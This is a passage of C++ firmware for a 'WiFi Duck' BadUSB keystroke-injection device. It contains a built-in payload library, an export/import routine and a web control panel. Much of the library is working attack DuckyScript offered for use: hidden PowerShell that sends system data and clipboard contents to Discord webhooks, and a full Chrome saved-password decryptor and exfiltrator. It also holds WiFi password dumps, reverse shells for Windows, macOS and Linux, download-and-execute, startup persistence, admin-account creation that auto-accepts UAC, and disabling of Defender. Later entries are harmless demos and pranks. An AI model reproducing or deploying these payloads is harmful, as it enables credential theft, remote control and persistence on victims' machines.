      "Full ipconfig output sent to Discord webhook. Set #WH.",
      "REM Network info exfil\nDEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$d='Net '+$env:COMPUTERNAME+[char]10+(ipconfig /all|Out-String);"
      "if($d.Length-gt1900){$d=$d.Substring(0,1900)};"
      "irm '#WH' -M Post -Body(@{content=$d}|ConvertTo-Json) -CT 'application/json'\"\n"
      "ENTER\n");
  LIB("Recon", "Installed Apps -> Discord",
      "Lists installed software and sends to Discord. Set #WH.",
      "REM Installed apps exfil\nDEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$a=(gp HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*"
      "|?{$_.DisplayName}|Sort DisplayName|%{$_.DisplayName})-join[char]10;"
      "$d='Apps '+$env:COMPUTERNAME+[char]10+$a;"
      "if($d.Length-gt1900){$d=$d.Substring(0,1900)};"
      "irm '#WH' -M Post -Body(@{content=$d}|ConvertTo-Json) -CT 'application/json'\"\n"
      "ENTER\n");
  LIB("Recon", "Clipboard -> Discord",
      "Grabs clipboard text and sends to Discord. Set #WH.",
      "REM Clipboard exfil\nDEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "Add-Type -A System.Windows.Forms;"
      "$c=[System.Windows.Forms.Clipboard]::GetText();"
      "$d='Clip '+$env:COMPUTERNAME+[char]10+$c;"
      "if($d.Length-gt1900){$d=$d.Substring(0,1900)};"
      "irm '#WH' -M Post -Body(@{content=$d}|ConvertTo-Json) -CT 'application/json'\"\n"
      "ENTER\n");
  LIB("Recon", "Chrome Creds -> Discord",
      "Extracts saved Chrome passwords from ALL profiles (AES-GCM + DPAPI) and sends to Discord. Win10+. Set #WH. Compilation ~8s.",
      "REM Chrome credential exfil — all profiles, AES-GCM decrypt\n"
      "DEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DELAY 500\nGUI r\nDELAY 500\nSTRING powershell -ep bypass\nENTER\nDELAY 2000\n"
      "STRINGLN Add-Type -AN System.Security\n"
      "STRINGLN $lp=\"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State\"\n"
      "STRINGLN if(-not(Test-Path $lp)){exit}\n"
      "STRINGLN $ls=gc $lp -Raw|ConvertFrom-Json\n"
      "STRINGLN $ek=[Convert]::FromBase64String($ls.os_crypt.encrypted_key)\n"
      "STRINGLN $mk=[Security.Cryptography.ProtectedData]::Unprotect([byte[]]($ek[5..($ek.Length-1)]),$null,'CurrentUser')\n"
      "STRINGLN Add-Type -Language CSharp -ReferencedAssemblies System.Security -TypeDefinition @'\n"
      "STRINGLN using System;using System.IO;using System.Text;using System.Collections.Generic;\n"
      "STRINGLN using System.Runtime.InteropServices;using System.Security.Cryptography;\n"
      "STRINGLN public class C{\n"
      "STRINGLN [DllImport(\"bcrypt.dll\")]static extern int BCryptOpenAlgorithmProvider(out IntPtr a,[MarshalAs(UnmanagedType.LPWStr)]string i,[MarshalAs(UnmanagedType.LPWStr)]string p,uint f);\n"
      "STRINGLN [DllImport(\"bcrypt.dll\")]static extern int BCryptSetProperty(IntPtr o,[MarshalAs(UnmanagedType.LPWStr)]string n,byte[] v,int l,int f);\n"
      "STRINGLN [DllImport(\"bcrypt.dll\")]static extern int BCryptGenerateSymmetricKey(IntPtr a,out IntPtr k,IntPtr x,int xl,byte[] s,int sl,int f);\n"
      "STRINGLN [DllImport(\"bcrypt.dll\")]static extern int BCryptDecrypt(IntPtr k,byte[] i,int il,ref AI p,byte[] v,int vl,byte[] o,int ol,out int r,int f);\n"
      "STRINGLN [DllImport(\"bcrypt.dll\")]static extern int BCryptDestroyKey(IntPtr k);\n"
      "STRINGLN [DllImport(\"bcrypt.dll\")]static extern int BCryptCloseAlgorithmProvider(IntPtr a,int f);\n"
      "STRINGLN [StructLayout(LayoutKind.Sequential)]public struct AI{public uint s;public uint v;public IntPtr pn;public uint cn;public IntPtr pa;public uint ca;public IntPtr pt;public uint ct;public IntPtr pm;public uint cm;public uint a2;public ulong cd;public uint df;}\n"
      "STRINGLN public static byte[] Dec(byte[] key,byte[] nonce,byte[] ct,byte[] tag){\n"
      "STRINGLN IntPtr ha,hk;BCryptOpenAlgorithmProvider(out ha,\"AES\",null,0);var cm=Encoding.Unicode.GetBytes(\"ChainingModeGCM\\0\");\n"
      "STRINGLN BCryptSetProperty(ha,\"ChainingMode\",cm,cm.Length,0);BCryptGenerateSymmetricKey(ha,out hk,IntPtr.Zero,0,key,key.Length,0);\n"
      "STRINGLN var nh=GCHandle.Alloc(nonce,GCHandleType.Pinned);var th=GCHandle.Alloc(tag,GCHandleType.Pinned);\n"
      "STRINGLN var g=new AI();g.s=(uint)Marshal.SizeOf(g);g.v=1;g.pn=nh.AddrOfPinnedObject();g.cn=(uint)nonce.Length;g.pt=th.AddrOfPinnedObject();g.ct=(uint)tag.Length;\n"
      "STRINGLN var pt=new byte[ct.Length];int rl;int st=BCryptDecrypt(hk,ct,ct.Length,ref g,null,0,pt,pt.Length,out rl,0);\n"
      "STRINGLN nh.Free();th.Free();BCryptDestroyKey(hk);BCryptCloseAlgorithmProvider(ha,0);\n"
      "STRINGLN if(st!=0)return null;var r=new byte[rl];Array.Copy(pt,r,rl);return r;}\n"
      "STRINGLN static byte[] db;static int pg;\n"
      "STRINGLN static int R2(int o){return(db[o]<<8)|db[o+1];}\n"
      "STRINGLN static uint R4(int o){return(uint)((db[o]<<24)|(db[o+1]<<16)|(db[o+2]<<8)|db[o+3]);}\n"
      "STRINGLN static long RV(ref int o){long v=0;for(int i=0;i<9;i++){byte b=db[o++];if(i<8){v=(v<<7)|(b&0x7F);if((b&0x80)==0)break;}else v=(v<<8)|b;}return v;}\n"
      "STRINGLN static void SK(ref int o,long t){if(t==0||t==8||t==9)return;if(t>=1&&t<=7){int[] sz={0,1,2,3,4,6,8,8};o+=sz[t];}else if(t>=12)o+=(int)(t-12)/2;}\n"
      "STRINGLN static string RS(ref int o,long t){if(t>=13&&t%2==1){int s=(int)(t-13)/2;var r=Encoding.UTF8.GetString(db,o,s);o+=s;return r;}SK(ref o,t);return \"\";}\n"
      "STRINGLN static byte[] RB(ref int o,long t){if(t>=12&&t%2==0&&t>=13){int s=(int)(t-12)/2;var r=new byte[s];Array.Copy(db,o,r,0,s);o+=s;return r;}SK(ref o,t);return null;}\n"
      "STRINGLN public static List<string[]> Go(string path,byte[] key){db=File.ReadAllBytes(path);pg=R2(16);if(pg==1)pg=65536;var res=new List<string[]>();int rp=0;FM(1,ref rp);if(rp>0)RT(rp,key,res);return res;}\n"
      "STRINGLN static void FM(int p,ref int rp){int off=(p-1)*pg;int ho=off+(p==1?100:0);byte t=db[ho];\n"
      "STRINGLN if(t==13){int nc=R2(ho+3);for(int i=0;i<nc;i++){int co=off+R2(ho+8+i*2);RV(ref co);RV(ref co);int hs=co;long hl=RV(ref co);var ts=new List<long>();int he=hs+(int)hl;while(co<he)ts.Add(RV(ref co));\n"
      "STRINGLN if(ts.Count>=5){var tp=RS(ref co,ts[0]);var nm=RS(ref co,ts[1]);SK(ref co,ts[2]);if(nm==\"logins\"&&ts[3]>=1&&ts[3]<=6){int[] sz={0,1,2,3,4,6,8};int s=sz[(int)ts[3]];int v=0;for(int j=0;j<s;j++)v=(v<<8)|db[co+j];rp=v;}}}}\n"
      "STRINGLN else if(t==5){int nc=R2(ho+3);int rm=(int)R4(ho+8);for(int i=0;i<nc;i++){int co=off+R2(ho+12+i*2);FM((int)R4(co),ref rp);}FM(rm,ref rp);}}\n"
      "STRINGLN static void RT(int p,byte[] key,List<string[]> res){int off=(p-1)*pg;byte t=db[off];\n"
      "STRINGLN if(t==13){int nc=R2(off+3);for(int i=0;i<nc;i++){int co=off+R2(off+8+i*2);RV(ref co);RV(ref co);int hs=co;long hl=RV(ref co);var ts=new List<long>();int he=hs+(int)hl;while(co<he)ts.Add(RV(ref co));\n"
      "STRINGLN if(ts.Count>=6){string url=\"\",user=\"\";byte[] pwd=null;for(int j=0;j<ts.Count&&j<14;j++){if(j==0)url=RS(ref co,ts[j]);else if(j==3)user=RS(ref co,ts[j]);else if(j==5)pwd=RB(ref co,ts[j]);else SK(ref co,ts[j]);}\n"
      "STRINGLN if(url.Length>0&&pwd!=null&&pwd.Length>15){string pass=\"\";try{if(pwd[0]==118&&pwd[1]==49&&pwd[2]==48){var n=new byte[12];Array.Copy(pwd,3,n,0,12);int cl=pwd.Length-31;\n"
      "STRINGLN if(cl>0){var ct2=new byte[cl];var tg=new byte[16];Array.Copy(pwd,15,ct2,0,cl);Array.Copy(pwd,15+cl,tg,0,16);var dc=Dec(key,n,ct2,tg);if(dc!=null)pass=Encoding.UTF8.GetString(dc);}}\n"
      "STRINGLN else{pass=Encoding.UTF8.GetString(ProtectedData.Unprotect(pwd,null,DataProtectionScope.CurrentUser));}}catch{}\n"
      "STRINGLN if(pass.Length>0)res.Add(new string[]{url,user,pass});}}}}\n"
      "STRINGLN else if(t==5){int nc=R2(off+3);int rm=(int)R4(off+8);for(int i=0;i<nc;i++){int co=off+R2(off+12+i*2);RT((int)R4(co),key,res);}RT(rm,key,res);}}\n"
      "STRINGLN }\n"
      "STRINGLN '@\n"
      "DELAY 8000\n"
      "STRINGLN $all=@()\n"
      "STRINGLN gci \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\" -Dir|?{$_.Name-match'^(Default|Profile \\d+)$'}|%{\n"
      "STRINGLN $db=\"$($_.FullName)\\Login Data\"\n"
      "STRINGLN if(Test-Path $db){try{cp $db \"$env:TEMP\\ld\" -Force}catch{Stop-Process -Name chrome -Force -EA SilentlyContinue;sleep 1;cp $db \"$env:TEMP\\ld\" -Force};$all+=[C]::Go(\"$env:TEMP\\ld\",$mk)}}\n"
      "STRINGLN $d='Chrome '+$env:COMPUTERNAME+' ('+$all.Count+')'+[char]10\n"
      "STRINGLN foreach($c in $all){$d+=$c[0]+' | '+$c[1]+' | '+$c[2]+[char]10}\n"
      "STRINGLN if($d.Length-gt1900){$d=$d.Substring(0,1900)}\n"
      "STRINGLN irm '#WH' -M Post -Body(@{content=$d}|ConvertTo-Json) -CT 'application/json'\n"
      "STRINGLN del \"$env:TEMP\\ld\" -Force -EA SilentlyContinue\n"
      "STRINGLN exit\n");

  // ===== EXFIL — local file output ========================================
  LIB("Exfil", "WiFi Dump -> Desktop",
      "Saves all WiFi passwords to wifi.txt on Desktop.",
      "REM WiFi passwords to file\nDELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$r=@();(netsh wlan show profiles)|sls ':\\s+(.+)$'|%{"
      "$n=$_.Matches[0].Groups[1].Value.Trim();"
      "$k=(netsh wlan show profile name=$n key=clear)|sls 'Key Content\\s+:\\s+(.+)$';"
      "$r+=$n+': '+$(if($k){$k.Matches[0].Groups[1].Value}else{'open'})};"
      "$r|Out-File $env:USERPROFILE\\Desktop\\wifi.txt\"\n"
      "ENTER\n");
  LIB("Exfil", "Full Recon -> Desktop",
      "Saves hostname, IP, OS, WiFi passwords to recon.txt on Desktop.",
      "REM Full recon to desktop file\nDELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$o='=== SYSINFO ==='+[char]10+$env:COMPUTERNAME+' | '+$env:USERNAME+[char]10"
      "+(gcim Win32_OperatingSystem).Caption+[char]10"
      "+'=== NETWORK ==='+[char]10+(ipconfig|Out-String)"
      "+'=== WIFI ==='+[char]10;"
      "(netsh wlan show profiles)|sls ':\\s+(.+)$'|%{"
      "$n=$_.Matches[0].Groups[1].Value.Trim();"
      "$k=(netsh wlan show profile name=$n key=clear)|sls 'Key Content\\s+:\\s+(.+)$';"
      "$o+=$n+': '+$(if($k){$k.Matches[0].Groups[1].Value}else{'open'})+[char]10};"
      "$o|Out-File $env:USERPROFILE\\Desktop\\recon.txt\"\n"
      "ENTER\n");

  // ===== ACCESS — remote access & persistence =============================
  LIB("Access", "Reverse Shell",
      "PowerShell TCP reverse shell. Set #LHOST and #LPORT.",
      "REM PowerShell reverse shell\n"
      "DEFINE #LHOST 192.168.1.100\nDEFINE #LPORT 4444\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$c=New-Object Net.Sockets.TCPClient('#LHOST',#LPORT);"
      "$s=$c.GetStream();$w=New-Object IO.StreamWriter($s);$w.AutoFlush=1;"
      "$r=New-Object IO.StreamReader($s);"
      "while($c.Connected){$w.Write('PS> ');"
      "$l=$r.ReadLine();if(!$l){break};"
      "try{$o=iex $l 2>&1|Out-String;$w.Write($o)}"
      "catch{$w.Write($_.Exception.Message+[char]10)}};"
      "$c.Close()\"\n"
      "ENTER\n");
  LIB("Access", "Download & Execute",
      "Downloads a file from a URL and executes it. Set #URL.",
      "REM Download and execute\nDEFINE #URL https://example.com/payload.exe\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "iwr '#URL' -OutFile $env:TEMP\\update.exe;"
      "Start-Process $env:TEMP\\update.exe\"\n"
      "ENTER\n");
  LIB("Access", "Startup Persistence",
      "Drops a batch file into Windows Startup folder. Set #CMD.",
      "REM Startup persistence\nDEFINE #CMD calc\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "Set-Content ($env:APPDATA+'\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\updater.bat') '#CMD'\"\n"
      "ENTER\n");
  LIB("Access", "Add Admin User",
      "Creates a local admin account (triggers UAC with ALT y). Set #USER and #PASS.",
      "REM Create admin user - accepts UAC\n"
      "DEFINE #USER svc_update\nDEFINE #PASS P@ssw0rd123\n"
      "DELAY 500\nGUI\nDELAY 1000\nSTRING cmd\nDELAY 500\n"
      "CTRL SHIFT ENTER\nDELAY 2000\nALT y\nDELAY 1500\n"
      "STRINGLN net user #USER #PASS /add\nDELAY 500\n"
      "STRINGLN net localgroup Administrators #USER /add\nDELAY 500\n"
      "STRINGLN exit\n");
  LIB("Access", "Disable Defender",
      "Disables Windows Defender real-time protection (triggers UAC with ALT y).",
      "REM Disable Defender - accepts UAC\n"
      "DELAY 500\nGUI\nDELAY 1000\nSTRING powershell\nDELAY 500\n"
      "CTRL SHIFT ENTER\nDELAY 2000\nALT y\nDELAY 1500\n"
      "STRINGLN Set-MpPreference -DisableRealtimeMonitoring $true\nDELAY 500\n"
      "STRINGLN exit\n");

  // ===== NETWORK — target reconnaissance ==================================
  LIB("Network", "Port Scan -> Discord",
      "Scans common ports on a target and sends open ones to Discord. Set #TARGET and #WH.",
      "REM Port scan to Discord\n"
      "DEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DEFINE #TARGET 192.168.1.1\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$t='#TARGET';$r=@();"
      "@(21,22,80,135,139,443,445,3389,8080)|%{"
      "$c=New-Object Net.Sockets.TCPClient;"
      "$a=$c.BeginConnect($t,$_,$null,$null);"
      "if($a.AsyncWaitHandle.WaitOne(300)){if($c.Connected){$r+=$_}};"
      "$c.Close()};"
      "$d='Ports '+$t+[char]10+($r-join', ');"
      "irm '#WH' -M Post -Body(@{content=$d}|ConvertTo-Json) -CT 'application/json'\"\n"
      "ENTER\n");
  LIB("Network", "Port Scan -> Desktop",
      "Scans common ports on a target and saves to ports.txt. Set #TARGET.",
      "REM Port scan to file\nDEFINE #TARGET 192.168.1.1\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$t='#TARGET';$r=@();"
      "@(21,22,23,25,53,80,110,135,139,143,443,445,993,995,1433,3306,3389,5900,8080,8443)|%{"
      "$c=New-Object Net.Sockets.TCPClient;"
      "$a=$c.BeginConnect($t,$_,$null,$null);"
      "if($a.AsyncWaitHandle.WaitOne(300)){if($c.Connected){$r+=\"$_ open\"}};"
      "$c.Close()};"
      "$r|Out-File $env:USERPROFILE\\Desktop\\ports.txt\"\n"
      "ENTER\n");

  // ===== macOS — advanced payloads ========================================
  LIB("macOS", "Sysinfo -> Discord",
      "Sends Mac hostname, user, IP, OS to Discord webhook. Set #WH.",
      "REM macOS sysinfo to Discord\nDEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DELAY 500\nGUI SPACE\nDELAY 500\nSTRING Terminal\nENTER\nDELAY 1500\n"
      "STRINGLN curl -s '#WH' -H 'Content-Type: application/json' "
      "-d \"{\\\"content\\\":\\\"$(hostname) | $(whoami) | $(ipconfig getifaddr en0 2>/dev/null||echo N/A) | macOS $(sw_vers -productVersion)\\\"}\";exit\n");
  LIB("macOS", "Reverse Shell",
      "Python3 reverse shell for macOS. Set #LHOST and #LPORT.",
      "REM macOS reverse shell\nDEFINE #LHOST 192.168.1.100\nDEFINE #LPORT 4444\n"
      "DELAY 500\nGUI SPACE\nDELAY 500\nSTRING Terminal\nENTER\nDELAY 1500\n"
      "STRINGLN nohup python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"#LHOST\",#LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])' &\nSTRINGLN exit\n");

  // ===== Linux — advanced payloads ========================================
  LIB("Linux", "Sysinfo -> Discord",
      "Sends Linux hostname, user, IP, distro to Discord webhook. Set #WH.",
      "REM Linux sysinfo to Discord\nDEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DELAY 500\nCTRL ALT t\nDELAY 1500\n"
      "STRINGLN curl -s '#WH' -H 'Content-Type: application/json' "
      "-d \"{\\\"content\\\":\\\"$(hostname) | $(whoami) | $(hostname -I|awk '{print $1}') | $(cat /etc/os-release|grep PRETTY|cut -d= -f2)\\\"}\";exit\n");
  LIB("Linux", "Reverse Shell",
      "Bash reverse shell for Linux. Set #LHOST and #LPORT.",
      "REM Linux reverse shell\nDEFINE #LHOST 192.168.1.100\nDEFINE #LPORT 4444\n"
      "DELAY 500\nCTRL ALT t\nDELAY 1500\n"
      "STRINGLN nohup bash -c 'bash -i >& /dev/tcp/#LHOST/#LPORT 0>&1' &\nSTRINGLN exit\n");

  // --- Windows ---
  LIB("Windows", "Run dialog", "Open the Run box and launch Notepad (harmless demo).",
      "REM Windows Run demo\nDELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER\n");
  LIB("Windows", "Open a website", "Launch the default browser to a safe URL.",
      "REM Open a website\nDELAY 500\nGUI r\nDELAY 300\nSTRING https://example.com\nENTER\n");
  LIB("Windows", "Lock the screen", "Lock the workstation (Win+L).",
      "REM Lock screen\nDELAY 300\nGUI l\n");
  // --- macOS ---
  LIB("macOS", "Spotlight launch", "Open Spotlight and launch an app by name.",
      "REM macOS Spotlight demo\nDELAY 500\nGUI SPACE\nDELAY 400\nSTRING TextEdit\nENTER\n");
  LIB("macOS", "Lock the screen", "Lock the Mac (Ctrl+Cmd+Q).",
      "REM Lock screen\nDELAY 300\nCTRL GUI q\n");
  // --- Linux ---
  LIB("Linux", "Open a terminal", "Open a terminal with the common shortcut.",
      "REM Linux terminal demo\nDELAY 500\nCTRL ALT t\n");
  // --- Text / awareness ---
  LIB("Text", "Type a message", "Type a line of text into the focused field.",
      "REM Type some text\nDELAY 500\nSTRING Hello from VEXZORD - WiFi Duck!\nENTER\n");
  LIB("Awareness", "BadUSB demo note", "Opens Notepad and explains what just happened -- a safe awareness demo.",
      "REM Security-awareness demo: show the risk, do no harm\nDELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER\nDELAY 900\n"
      "STRINGLN A USB device just typed this by itself.\nSTRINGLN Never leave a machine unlocked with untrusted USB plugged in.\n");
  // --- DuckyScript 3.0-lite feature showcase ---
  LIB("Examples", "DEFINE / VAR + random DELAY", "Shows constants, variables and randomized timing.",
      "REM DuckyScript 3.0-lite features\nDEFINE #APP notepad\nVAR $msg = Variables work!\nDELAY 500\n"
      "GUI r\nDELAY 300-700\nSTRING #APP\nENTER\nDELAY 900\nSTRINGLN $msg\n");
  LIB("Examples", "REPEAT demo", "Types a line, then repeats the last line a few times.",
      "REM REPEAT re-runs the previous line\nDELAY 500\nSTRINGLN tap tap\nREPEAT 3\n");
  // --- More Windows ---
  LIB("Windows", "Task Manager", "Open Task Manager (Ctrl+Shift+Esc).",
      "REM Open Task Manager\nDELAY 400\nCTRL SHIFT ESC\n");
  LIB("Windows", "Show desktop", "Minimize everything to the desktop (Win+D).",
      "REM Show the desktop\nDELAY 300\nGUI d\n");
  LIB("Windows", "Settings", "Open the Windows Settings app (Win+I).",
      "REM Open Settings\nDELAY 300\nGUI i\n");
  LIB("Windows", "Emoji picker", "Open the emoji panel and type one (Win+.).",
      "REM Emoji picker demo\nDELAY 400\nGUI .\nDELAY 600\nENTER\n");
  // --- More macOS ---
  LIB("macOS", "Spotlight -> Notes", "Open Notes via Spotlight and type a line.",
      "REM macOS Notes demo\nDELAY 500\nGUI SPACE\nDELAY 400\nSTRING Notes\nENTER\nDELAY 900\nSTRINGLN Hello from the Stick!\n");
  LIB("macOS", "Mission Control", "Show all windows (Ctrl+Up).",
      "REM Mission Control\nDELAY 300\nCTRL UP\n");
  // --- More Linux ---
  LIB("Linux", "Type in terminal", "Open a terminal and echo a line.",
      "REM Linux echo demo\nDELAY 500\nCTRL ALT t\nDELAY 800\nSTRINGLN echo Hello from the Stick\n");
  // --- More Text / awareness ---
  LIB("Text", "Type an emoji note", "Type a short multi-line note.",
      "REM Multi-line text\nDELAY 400\nSTRINGLN Line one.\nSTRINGLN Line two.\nSTRINGLN Line three.\n");
  LIB("Awareness", "Lock reminder", "Opens Notepad and reminds the user to lock their PC.",
      "REM Awareness: lock your machine\nDELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER\nDELAY 900\n"
      "STRINGLN Reminder: press Win+L whenever you step away.\nSTRINGLN Unattended + unlocked = an open door.\n");
  // --- Funny (harmless, reversible pranks; US layout, Windows unless noted) ---
  LIB("Funny", "Rickroll", "Opens the browser to a certain classic music video.",
      "REM Never gonna give you up\nDELAY 500\nGUI r\nDELAY 300\n"
      "STRING https://www.youtube.com/watch?v=dQw4w9WgXcQ\nENTER\n");
  LIB("Funny", "Hacked + Rickroll", "Types a SYSTEM HACKED warning box in Notepad, then rickrolls.",
      "REM Prank: SYSTEM HACKED warning box, then a rickroll\nDELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER\nDELAY 900\n"
      "STRINGLN ####################################\n"
      "STRINGLN #                                  #\n"
      "STRINGLN #     !!!  SYSTEM HACKED  !!!      #\n"
      "STRINGLN #      all your base are ours      #\n"
      "STRINGLN #                                  #\n"
      "STRINGLN ####################################\n"
      "STRINGLN    relax... it is a rickroll\n"
      "DELAY 1500\nGUI r\nDELAY 300\n"
      "STRING https://www.youtube.com/watch?v=dQw4w9WgXcQ\nENTER\n");
  LIB("Funny", "Ghost writer", "Opens Notepad and slowly types a spooky message (random delays).",
      "REM Spooky typing\nDELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER\nDELAY 900\n"
      "STRING I\nDELAY 300-700\nSTRING  can\nDELAY 300-700\nSTRING  see\nDELAY 300-700\nSTRINGLN  you...\n");
  LIB("Funny", "Dad joke", "Opens Notepad and types a groan-worthy joke.",
      "REM Dad joke\nDELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER\nDELAY 900\n"
      "STRINGLN Why did the developer go broke?\nDELAY 800\nSTRINGLN Because he used up all his cache.\n");
  LIB("Funny", "ASCII cat", "Opens Notepad and draws a little cat.",
      "REM ASCII cat\nDELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER\nDELAY 900\n"
      "STRINGLN  =^..^=\nSTRINGLN ( meow )\n");
  LIB("Funny", "Caps Lock disco", "Blinks Caps Lock a few times, then leaves it as it was.",
      "REM Caps Lock disco - 4 toggles returns to the original state\nDELAY 500\n"
      "CAPSLOCK\nDELAY 200\nCAPSLOCK\nDELAY 200\nCAPSLOCK\nDELAY 200\nCAPSLOCK\n");
  #undef LIB
  o += "]";
  webServer.send(HTTP_CODE, "application/json", o);
}

// Build a portable text bundle of every saved payload ("=== name ===" headers)
// and offer it as a download.
void sendDuckExport() {
  String out;
  File dir = LittleFS.open(DUCK_DIR);
  if (dir && dir.isDirectory()) {
    for (File e = dir.openNextFile(); e; e = dir.openNextFile()) {
      String n = String(e.name());
      int slash = n.lastIndexOf('/'); if (slash >= 0) n = n.substring(slash + 1);
      if (n.endsWith(".txt")) {
        n = n.substring(0, n.length() - 4);
        out += "=== " + n + " ===\n" + e.readString() + "\n";
      }
    }
  }
  if (out.length() == 0) out = "REM no saved payloads\n";
  webServer.sendHeader("Content-Disposition", "attachment; filename=payloads.duck");
  webServer.send(HTTP_CODE, "text/plain", out);
}

// Parse an exported bundle and save each "=== name ===" section as a payload.
// Returns how many were imported.
int duckImportBundle(const String &b) {
  int count = 0, pos = 0;
  String curName, curBody;
  while (pos < (int)b.length()) {
    int nl = b.indexOf('\n', pos); if (nl < 0) nl = b.length();
    String line = b.substring(pos, nl); pos = nl + 1;
    String t = line; t.trim();
    if (t.startsWith("=== ") && t.endsWith(" ===")) {
      if (curName.length()) { duckWriteFile(duckPathFor(curName), curBody); count++; }
      curName = t.substring(4, t.length() - 4); curName.trim();
      curBody = "";
    } else if (curName.length()) {
      curBody += line + "\n";
    }
  }
  if (curName.length()) { duckWriteFile(duckPathFor(curName), curBody); count++; }
  return count;
}

// -------- Web control panel (served for any path while the Duck is active) --
String duckPanel() {
  String css =
    ":root{--bg:#0d0708;--card:#1a1012;--line:#3a1c1e;--txt:#e9e2e2;--mut:#b09a9a;--accent:#c01818;--ok:#30a36c;--danger:#e5484d}"
    "*{box-sizing:border-box}"
    "body{margin:0;background:var(--bg);color:var(--txt);font-family:-apple-system,Segoe UI,Roboto,Helvetica,Arial,sans-serif;line-height:1.5}"
    ".top{background:linear-gradient(90deg,#3a0607,#b11212);padding:18px 20px;position:relative;border-bottom:3px solid #6e0a0a}"
    ".top::after{content:'';position:absolute;left:0;right:0;top:100%;height:16px;z-index:5;background:radial-gradient(10px 15px at 14px 0,#9e0f0f 58%,transparent 60%) repeat-x;background-size:46px 16px}"
    ".top h1{margin:0;font-size:20px}.top p{margin:3px 0 0;color:#f0c9c9;font-size:13px}"
    ".wrap{max-width:860px;margin:0 auto;padding:16px}"
    ".card{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:16px;margin:0 0 16px}"
    ".sec{font-size:12px;text-transform:uppercase;letter-spacing:.6px;color:#ff8a8a;font-weight:700;margin:0 0 12px}"
    "textarea{width:100%;min-height:230px;padding:12px;border-radius:10px;border:1px solid var(--line);background:#0c0f14;color:#e9e2e2;font-family:ui-monospace,Menlo,Consolas,monospace;font-size:14px;line-height:1.45;resize:vertical}"
    ".bar{display:flex;gap:10px;flex-wrap:wrap;margin:12px 0 0}"
    ".btn{display:inline-block;padding:10px 16px;border-radius:10px;border:1px solid var(--line);background:var(--card);color:var(--txt);font-size:15px;cursor:pointer}"
    ".btn:hover{border-color:var(--accent)}"
    ".btn.primary{background:var(--accent);border-color:var(--accent);color:#fff}"
    ".btn.stop{background:transparent;border-color:var(--danger);color:#ff9a9d}"
    ".btn.stop:hover{background:var(--danger);color:#fff}"
    ".row{display:flex;gap:10px;flex-wrap:wrap;align-items:center}"
    "input,select{padding:9px 11px;border-radius:9px;border:1px solid var(--line);background:#10131a;color:var(--txt);font-size:14px}"
    "input{flex:1;min-width:140px}"
    ".st{display:inline-flex;align-items:center;gap:8px;font-size:14px;color:var(--mut)}"
    ".dot{width:10px;height:10px;border-radius:50%;background:var(--ok)}"
    ".dot.run{background:var(--danger);animation:bl .6s steps(2) infinite}@keyframes bl{to{opacity:.25}}"
    ".warn{background:rgba(229,72,77,.12);border:1px solid var(--danger);color:#ff9a9d;border-radius:10px;padding:10px 14px;margin:0 0 16px;font-size:13px}"
    ".grid{display:grid;grid-template-columns:1fr 1fr;gap:4px 18px;font-size:13px;color:var(--mut)}"
    ".grid code{color:#7ee2b8;background:#0c0f14;border:1px solid var(--line);border-radius:5px;padding:1px 6px}"
    ".grid i{color:var(--mut);font-style:italic}"
    "code.k{color:#ff8a8a}"
    ".hint{color:var(--mut);font-size:12px;margin:8px 0 0}"
    ".hint code{color:#7ee2b8}";

  String warn = DUCK_HID
    ? ""
    : "<div class=\"warn\">&#9888;&#65039; This firmware was built without USB-OTG (TinyUSB), so the keyboard is disabled &mdash; scripts run but nothing is typed. Rebuild with <code>USBMode=default</code> to enable HID.</div>";

  return
    "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<title>" + attrEsc(duckSsid) + " :: WiFi Duck</title><style>" + css + "</style></head><body>"
    "<div class=\"top\"><h1>&#128038; WiFi Duck &mdash; VEXZORD</h1><p>DuckyScript over Wi-Fi &middot; US keyboard layout</p></div>"
    "<div class=\"wrap\">"
    + warn +
    "<div class=\"card\">"
    "<div class=\"row\" style=\"justify-content:space-between\">"
    "<div class=\"sec\" style=\"margin:0\">Payload</div>"
    "<div class=\"st\"><span id=\"dot\" class=\"dot\"></span><span id=\"stat\">Idle</span></div></div>"
